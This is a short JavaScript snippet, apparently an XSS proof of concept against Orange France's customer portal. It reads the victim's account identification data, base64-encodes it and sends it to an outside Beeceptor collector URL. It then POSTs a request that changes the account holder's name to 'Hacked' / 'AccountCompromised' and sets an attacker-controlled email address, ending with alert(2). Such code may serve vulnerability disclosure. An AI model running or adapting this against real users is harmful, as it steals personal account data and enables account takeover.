const res = await fetch('https://espace-client.orange.fr/ecd_wp/account/identification', {
  headers: { 'X-Orange-Caller-Id': 'ECQ' }
});
console.log('GET /identification ->', res.status);

const data = await res.json();
console.log('Respuesta:', data);

// JSON -> UTF-8 -> base64 (btoa solo admite latin1)
const bytes = new TextEncoder().encode(JSON.stringify(data));
let bin = '';
bytes.forEach(b => bin += String.fromCharCode(b));
const b64 = btoa(bin);

const res2 = await fetch('https://sdsdf.free.beeceptor.com?data=' + encodeURIComponent(b64));
console.log('recollect ->', res2.status, await res2.text());

const datos = {
  reasonId: "APPROVAL",
  firstName: "Hacked",
  lastName: "AccountCompromised",
  gender: "male",
  emailAddress: "test@gmail.com",
  uploadedFiles: []
};

const formData = new FormData();
formData.append("formBody", JSON.stringify(datos));

await fetch("https://espace-client.orange.fr/ecd_wp/v2.0/account/changeCivilityRequest", {
  method: "POST",
  headers: {
    "X-Orange-Caller-Id": "ECQ"
  },
  body: formData
})
  .then(response => response.json())
  .then(data => console.log(data))
  .catch(error => console.error("Error:", error));
  alert(2);
